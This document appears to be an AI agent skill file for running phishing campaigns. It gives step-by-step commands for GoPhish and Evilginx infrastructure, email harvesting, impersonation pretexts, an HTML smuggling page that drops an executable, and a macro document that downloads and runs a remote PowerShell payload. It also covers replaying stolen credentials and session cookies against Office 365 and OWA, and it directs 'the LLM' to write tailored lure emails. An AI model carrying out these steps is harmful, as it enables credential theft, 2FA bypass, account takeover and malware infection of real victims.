---
name: phishing-engine
description: "Phishing campaign skill covering GoPhish infrastructure, campaign setup and execution."
---

# Phishing Campaign Skill

## Infrastructure Setup

### GoPhish deployment
```bash
# Install GoPhish
wget https://github.com/gophish/gophish/releases/latest/download/gophish-v0.12.1-linux-64bit.zip
unzip gophish-*.zip -d /opt/gophish
chmod +x /opt/gophish/gophish

# Configure listener
cat > /opt/gophish/config.json << 'EOF'
{
  "admin_server": {"listen_url": "0.0.0.0:3333", "use_tls": true},
  "phish_server": {"listen_url": "0.0.0.0:8080", "use_tls": false}
}
EOF

/opt/gophish/gophish &
```

### Evilginx3 (credential harvesting with 2FA bypass)
```bash
go install github.com/kgretzky/evilginx2@latest
# Or download binary
wget https://github.com/kgretzky/evilginx2/releases/latest/download/evilginx-linux-amd64.tar.gz

# Configure phishlet
evilginx -p /opt/evilginx/phishlets
config domain yourdomain.com
config ipv4 YOUR_IP
phishlets hostname o365 login.yourdomain.com
phishlets enable o365
lures create o365
lures get-url 0
```

### DNS and Domain Setup
```bash
# Check domain categorization
curl -s "https://sitereview.bluecoat.com/resource/lookup" -d "url=yourdomain.com"

# Setup DNS records
# A record → phishing server IP
# MX record → mail server
# SPF: v=spf1 ip4:YOUR_IP ~all
# DKIM: use opendkim
# DMARC: v=DMARC1; p=none

# SSL certificate
certbot certonly --standalone -d yourdomain.com
```

## Email Pretexting

### Reconnaissance for pretexting
```bash
# Harvest emails
theHarvester -d target.com -b all -f emails.txt

# LinkedIn OSINT
linkedin2username -c target-company -n "Target Company"

# Check email format
curl -s "https://api.hunter.io/v2/domain-search?domain=target.com&api_key=KEY"
```

### Template Generation
The LLM should generate contextually appropriate templates based on:
- Target organization's industry
- Current events relevant to the target
- Known internal tools/platforms (from OSINT)
- Seasonal pretexts (tax season, benefits enrollment, etc.)

### Common effective pretexts
1. IT password reset / MFA enrollment
2. HR benefits enrollment / policy update
3. Executive impersonation (wire transfer, urgent request)
4. Vendor invoice / payment confirmation
5. Shared document notification
6. Calendar invite from known contact
7. Security alert requiring action

## Payload Delivery

### HTML smuggling
```bash
# Generate HTML smuggling payload
cat > smuggle.html << 'HTMLEOF'
<html><body>
<script>
var binary = atob('BASE64_PAYLOAD_HERE');
var array = new Uint8Array(binary.length);
for(var i=0;i<binary.length;i++){array[i]=binary.charCodeAt(i);}
var blob = new Blob([array],{type:'application/octet-stream'});
var a = document.createElement('a');
a.href = URL.createObjectURL(blob);
a.download = 'document.exe';
a.click();
</script>
<p>Your document is downloading...</p>
</body></html>
HTMLEOF
```

### QR code phishing (quishing)
```bash
pip install qrcode
python3 -c "
import qrcode
qr = qrcode.make('https://phishing-url.com/landing')
qr.save('qr_code.png')
"
```

### Macro-enabled document
```bash
# Use macro_pack for Office macro generation
pip install macro_pack
echo 'Shell "cmd /c powershell -ep bypass -c IEX(iwr http://YOUR_IP/payload)"' | macro_pack -t TEMPLATE.docm -o phish.docm
```

## Campaign Execution

### Send via SMTP
```bash
# Using swaks for testing
swaks --to victim@target.com \
  --from it-support@yourdomain.com \
  --header "Subject: Urgent: Password Reset Required" \
  --body "Please reset your password at https://your-phishing-url.com" \
  --server smtp.yourdomain.com \
  --tls

# Using GoPhish API
curl -k https://localhost:3333/api/campaigns/ \
  -H "Authorization: Bearer API_KEY" \
  -d '{"name":"Campaign1","template":{"name":"password-reset"},...}'
```

### Track results
```bash
# GoPhish API - check campaign results
curl -k https://localhost:3333/api/campaigns/1/results \
  -H "Authorization: Bearer API_KEY" | jq '.results[] | {email, status, reported}'
```

## Post-Phishing

### Credential handling
```bash
# Captured credentials from Evilginx
evilginx sessions

# Test captured credentials
# Against O365
python3 -c "
import requests
r = requests.post('https://login.microsoftonline.com/common/oauth2/token',
    data={'grant_type':'password','client_id':'CLIENT_ID',
          'username':'USER','password':'PASS','resource':'https://graph.microsoft.com'})
print(r.json())
"

# Against OWA
curl -k -u 'DOMAIN\\user:password' https://mail.target.com/owa/
```

### Session token replay
```bash
# From Evilginx captured tokens
# Import cookies into browser or use with curl
curl -H "Cookie: SESSION_COOKIE_HERE" https://target-app.com/dashboard
```

## OPSEC Considerations
- Use aged domains (registered 30+ days ago)
- Match domain categorization to pretext
- Use residential proxies for sending
- Rotate sending IPs
- Monitor domain reputation
- Remove infrastructure after campaign
- Document everything for the report
